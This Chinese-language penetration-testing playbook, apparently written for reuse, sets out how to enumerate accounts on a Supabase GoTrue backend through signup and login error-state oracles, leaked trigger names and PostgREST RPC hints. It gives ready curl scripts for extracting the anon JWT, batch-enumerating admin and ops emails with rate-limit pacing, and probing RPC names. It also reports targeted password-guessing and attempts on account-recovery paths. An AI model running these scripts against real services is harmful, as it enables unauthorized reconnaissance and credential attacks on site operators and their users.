# Supabase GoTrue 账号存在性全判据（signup 四态 + 登录端点第五态）+ PGRST202 hint 反查真实 RPC 名

## 一、适用面与原理

Supabase 托管后端的 GoTrue 认证服务暴露在 `https://<REF>.supabase.co/auth/v1/`，前端 bundle 里硬编码公共 anon JWT（任何访问者可零成本取得）。两个端点各有一套账号判据，互补：

- `/auth/v1/signup` —— 判「该邮箱是否已注册」；
- `/auth/v1/token?grant_type=password` —— 判「该账户状态是否异常」。GoTrue 在 password grant 时先按 email 查 `auth.users` 及相关 schema；若主体 schema 处于异常状态（迁移残留、触发器、重复记录等导致查询报错），会返回 500 `Database error querying schema`，而**不是**统一的 400 `invalid_credentials`。

## 二、判据表

### 2.1 登录端点 `POST /auth/v1/token?grant_type=password`

| 邮箱状态 | HTTP | 响应 |
|---|---|---|
| 不存在 / 存在但口令错 | 400 | `{"code":400,"error_code":"invalid_credentials","msg":"Invalid login credentials"}`（两者逐字节同形，GoTrue 刻意不区分） |
| **schema 异常账号**（第五态） | 500 | `{"code":500,"error_code":"unexpected_failure","msg":"Database error querying schema","error_id":"<uuid，每次不同>"}` |
| 口令正确 | 200 | `{"access_token":...,"refresh_token":...,"user":{...}}` |
| 请求过频 | 429 | `over_request_rate_limit` / `over_email_send_rate_limit` |

**核心判据：同一口令下错误码只随邮箱主体变化，不随口令变化。** 异常主体换任意错口令都 500，正常主体/不存在邮箱同口令都是 400。

### 2.2 signup 端点（四态）

| 邮箱状态 | HTTP | 响应 |
|---|---|---|
| 目标域内**已注册** | 422 | `{"code":422,"error_code":"user_already_exists","msg":"User already registered"}` |
| 目标域内**不存在** | 500 | `{"code":"23514","message":"<业务触发器函数名>: <email>","hint":"reserved test domain or internal domain is not allowed for self-service signup"}` |
| **多记录账号**（`auth.users` 中非唯一记录） | 500 | `{"code":500,"error_code":"unexpected_failure","msg":"Database error finding user","error_id":"<uuid>"}` |
| 站外不存在（通用分支） | 500 | `{"code":500,"error_code":"unexpected_failure","msg":"Unexpected failure, please check server logs for more information"}` |

- 第三态（`23514`）把**业务侧自定义 PL/pgSQL 触发器函数名**原文回吐，属后端实现细节泄露；`23514` = `check_violation`，同时暴露「内部域/测试域不允许自助注册」的白名单逻辑。
- 第四态（`Database error finding user`）与通用 500 的 `error_code` 相同，**区分只靠 `msg` 全串**；常命中 `ops@`、`finance@`、`sales@` 这类运营脚本批量建的账号。

## 三、影响与危害

1. **管理员/运营账号精确标定**：`admin@<DOMAIN>` 在 signup 面返回 422 `user_already_exists`，确认其为后台真实注册用户；同法可枚举 `support@`、`info@`。
2. **异常高权主体优先标定**：登录面第五态把「存在且 schema 异常」的主体单独分叉出来（实例中 `root@<DOMAIN>` 恒定 500），比 signup 的布尔枚举更有指向性——这类账号往往是迁移/运维遗留的高权账号，值得优先定向深挖。
3. **内部实现细节泄露**：自定义触发器函数名、错误码语义、内域白名单逻辑、GoTrue `error_id` 一并暴露。
4. **暴露面收敛效率提升**：数秒内把模糊邮箱字典压成「已确认存在的少数账号」。

本漏洞**不泄露任何口令、token 或个人数据**，第五态也只是「账户状态异常」而非口令正确，故定级 low；杠杆作用明确。

## 四、前置条件

1. **anon JWT**：从 `https://<WWW_HOST>/` 或 `https://<ADMIN_HOST>/login` 的前端 chunk（`/_next/static/chunks/*.js`）中明文提取，payload 形如 `{"iss":"supabase","ref":"<REF>","role":"anon","exp":<将来时间>}`。两处出现同一 JWT 是常态。
2. **门禁自证**：`GET https://<REF>.supabase.co/auth/v1/settings` 返回 200 且 `disable_signup=false`（signup 面判据需要；token 面只需 anon key）。
3. **curl 必须 `--noproxy '*'`** 直连 `*.supabase.co`（走本机/企业 mitm 代理常拿不到真实响应）。
4. 无需任何账号凭据。

## 五、复现步骤

### 步骤 0：取 anon JWT

```bash
curl -sk --noproxy '*' https://<ADMIN_HOST>/login -o l.html
curl -sk --noproxy '*' "https://<ADMIN_HOST>/_next/static/chunks/app/login/page-<hash>.js" \
  | grep -oE 'eyJ[A-Za-z0-9_.-]{100,}'
# 或在首页列 chunk 后逐个下载再 grep
curl -sk --noproxy '*' https://<WWW_HOST>/ | grep -oE '/_next/static/chunks/[^"]+\.js'
```

也可在前端 chunk 中直接确认认证实现：grep `signInWithPassword` 与 `https://<ref>.supabase.co` —— 命中即说明后台登录的真实认证后端是 GoTrue，anon key 为设计公开值。

### 步骤 1：门禁自证（signup 面）

```bash
curl -sS --noproxy '*' "https://<REF>.supabase.co/auth/v1/settings" -H "apikey: $ANON"
# 200 {"external":{...,"email":true},"disable_signup":false,"mailer_autoconfirm":true}
```

### 步骤 2：登录端点第五态（最省请求，先跑）

```bash
SB=https://<REF>.supabase.co
login_probe(){ curl -sS --noproxy '*' -w '|%{http_code}\n' -X POST \
  "$SB/auth/v1/token?grant_type=password" -H "apikey: $ANON" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}"; sleep 1.5; }

login_probe root@<DOMAIN>  'Probe!23AaZz'   # 500 Database error querying schema  ← 第五态
login_probe root@<DOMAIN>  'Wrong2!xY'      # 仍 500，error_id 变化 ⇒ 与口令无关
login_probe root@<DOMAIN>  'Wrong3!aB'      # 第三次同样 500
login_probe admin@<DOMAIN> 'Probe!23AaZz'   # 400 invalid_credentials
login_probe support@<DOMAIN> 'Probe!23AaZz' # 400 invalid_credentials
login_probe zzqnx<rand>@example.com 'Probe!23AaZz'  # 400 invalid_credentials（与上行逐字节同形）
```

```text
HTTP 500
{"code":500,"error_code":"unexpected_failure","msg":"Database error querying schema","error_id":"01a1cdf7-1720-775d-8423-696c1ec399d6"}

HTTP 400
{"code":400,"error_code":"invalid_credentials","msg":"Invalid login credentials"}
```

判定要点：

- **口令维度对照**：同一异常主体换 ≥2 个不同口令，必须仍 500；`error_id` 每次不同 ⇒ 与口令无关、非缓存。
- **主体维度对照**：同一口令打正常账号与不存在邮箱，必须 400 且逐字节同形 ⇒ 排除「该站对任何邮箱都同一态」。
- `error_id` 只是请求追踪 id，不能当账号标识；它的「每次变化」恰是「非缓存」的证据。
- 第五态**不等于口令正确**：响应体不含 `access_token`/`refresh_token`/任何 user 字段。

### 步骤 3：判定管理员/运营账号存在（signup 面）

```bash
for e in admin support info; do
curl -sS --noproxy '*' -X POST "$SB/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$e@<DOMAIN>\",\"password\":\"Probe!23AaZz\"}"; echo; sleep 1.6
done
```

```text
HTTP 422
{"code":422,"error_code":"user_already_exists","msg":"User already registered"}
```

### 步骤 4：内部函数名泄露（域内不存在地址）

```bash
curl -sS --noproxy '*' -X POST "$SB/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"zzqprobe<random>@<DOMAIN>","password":"Probe!23AaZz"}'
```

```text
HTTP 500
{"code":"23514","message":"<业务触发器函数名>: zzqprobe<random>@<DOMAIN>",
 "hint":"reserved test domain or internal domain is not allowed for self-service signup"}
```

### 步骤 5：第四态（多记录账号）

```bash
curl -sS --noproxy '*' -X POST "$SB/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"ops@<DOMAIN>","password":"Probe!23AaZz"}'
```

```text
HTTP 500
{"code":500,"error_code":"unexpected_failure",
 "msg":"Database error finding user",
 "error_id":"<uuid，每次变化>"}
```

### 步骤 6：阴性对照（站外不存在地址）

```bash
-d '{"email":"nxz<random8>@protonmail.com","password":"Probe!23AaZz"}'
```

`HTTP 500 {"code":500,"error_code":"unexpected_failure","msg":"Unexpected failure, please check server logs for more information"}`

⇒ 证明各态由目标域真实状态触发，而非任意请求的噪声。

### 步骤 7：阳性对照（自建且已知存在的账号）

对任务内自建、已注册的账号发同样 signup 请求 → 必须同样 422 `user_already_exists` ⇒ 坐实 422 的语义为「已注册」。

> **三类对照不可省**：阳性、域内阴性（23514）、站外阴性（通用 500）。只跑「已注册/不存在」两态，无法排除「该实例对任何邮箱都返回同一态」。

### 步骤 8：批量枚举

每请求串行 ≥1.5~1.6s 即可，无频控。典型命中「域内不存在」的样本：`test@`、`demo@`、`qa@`、`sandbox@`、`guest@`、`trial@<DOMAIN>`、`<tag>+spray@<DOMAIN>`、`<tag>@sub.<DOMAIN>`；典型命中第四态的是 `ops@`、`finance@`、`sales@` 这类由运营侧脚本/迁移批量创建的账号。

## 六、判据归一化特性（决定哪些变体是废动作）

| 变体 | 结果 | 含义 |
|---|---|---|
| `ZZTAG1@<DOMAIN>`（大写） | 23514，回显被降为小写 | 服务端 `lower()` 归一化，大小写变体无法绕过黑名单或制造假阳性 |
| `admin+probe@<DOMAIN>` | 23514（落「不存在」分支） | 未做 plus alias 归一化，`admin+xxx` 不能用于探测 `admin@` |
| `<tag>@sub.<DOMAIN>` | 23514 | 黑名单是整域后缀匹配，不能靠子域自助注册绕过 |
| `...@<DOMAIN>. `（尾点+空格） | 400 `validation_failed` "Unable to validate email address: invalid format" | 格式校验前置 |

## 七、串联：用泄露的函数名换真实 RPC 名（PGRST202 hint oracle）

回显的触发器函数名通常**不可**经 PostgREST 调用（`POST /rest/v1/rpc/<名>` → 404 `PGRST202`），但该报错的 `hint` 会带出「Perhaps you meant to call the function public.<真实函数名>」；换错形参名时 `details` 还会回显具体参数名。据此可无鉴权枚举 public schema 的 RPC 函数名与精确签名。

```bash
for s in stats email card voucher order user festival plan; do
  curl -sS --noproxy '*' -X POST "https://<REF>.supabase.co/rest/v1/rpc/${s}_zzq_probe" \
    -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
    -H 'Content-Type: application/json' -d '{}' \
    | python3 -c "import json,sys;print('$s',(json.load(sys.stdin).get('hint') or ''))"
  sleep 1.5
done
```

注意：函数名确认存在后，`{}` 仍可能报 `PGRST202`——那是**签名不匹配**而非函数不存在；必须补齐精确形参名。少数零参函数（如 `get_cdk_stats`）直接 200 但返回 `[]`，多被 RLS/内部权限滤空，需另判。

## 八、该漏洞的利用上限（实测全部阴性，别重复走）

1. **定向弱凭据验证**：`POST /auth/v1/token?grant_type=password` 无验证码、无锁定，串行 ≥1.8s。跨两轮任务累计约 65 次（含 15 条针对性口令）全部 `invalid_credentials`，未取得任何 `access_token`。**注意唯一例外**：`root@<DOMAIN>` 恒 500（schema 异常，见第二节 2.1），那不是口令命中，不可误判为弱凭据成立。
2. **自研后台口令接口不成立**：`POST /api/auth/login`（`--resolve` 直连源站免质询）返回 `401 {"success":false,"message":"请先登录"}` —— 该接口要求先有会话，不是口令校验面。
3. **账号恢复/取码路径被限流封死**：`POST /auth/v1/recover` 与 `POST /auth/v1/otp {"create_user":false}` 均 `429 {"error_code":"over_email_send_rate_limit"}`（项目级邮件限流），无法凭此接管账号。

结论：**「能判定账号存在/状态异常」不等于「能取得权限」**；本条是暴露面收敛工具，不是接管链。若需真实会话，改走目标自研注册链（见本靶标其他条目）。

## 九、证伪条件

- signup 面：若 `admin@` 任一口令返回 `access_token`，或 `/auth/v1/recover` 返回 200 且带 token/验证码，或自研 `/api/auth/login` 对纯口令返回非 401，则应改判更高类结论。
- signup 面：若 `admin@` 复测翻转成 23514、或随机域内地址跑出 422、或第四态某轮变成通用 `Unexpected failure`，则该判据不成立。
- **登录面（第五态）**：若异常主体某次返回 400 `invalid_credentials`，或 500 `Database error querying schema` 在不存在邮箱上复现，则「按账户状态分叉」不成立（说明是 DB 全局故障或统一错误包装）。

## 十、失败常见原因

| 现象 | 原因 |
|---|---|
| 401 / invalid JWT | 未带 `apikey` 或 anon JWT 已随构建轮换过期 |
| 全部邮箱同一状态（signup 面） | 该实例 `disable_signup=true`，或网关做了统一错误包装，本条不适用 |
| 连不上 / TLS 异常 | 走了本机代理，改 `--noproxy '*'` 直连 `*.supabase.co` |
| 23514 但无函数名 | 该实例未装自定义触发器，只泄「内域不允许注册」语义 |
| 只有通用 500，没有第四态 | 该项目 `auth.users` 无重复记录账号，第四态本就可能不出现——不出现不等于判据无效，用阳性/阴性对照自证即可 |
| 第四态与通用 500 混判 | 两者 `error_code` 相同，必须比对 `msg` 全串，并做两轮复核排除限流伪影 |
| **token 面所有邮箱都 400** | schema 正常、无异常主体——第五态不出现属正常，不等于判据无效 |
| **token 面 500 在不存在邮箱上也出现** | 是数据库全局故障/统一错误包装，第五态判据作废，别当账号分叉 |
| **把 500 当口令正确** | 第五态响应无任何 token/user 字段；只有 200 + `access_token` 才是命中 |
| 单轮出现异常态就下结论 | 限流降级会把分支压成统一错误；所有判据都要「同批次 + 两轮」稳定才算数 |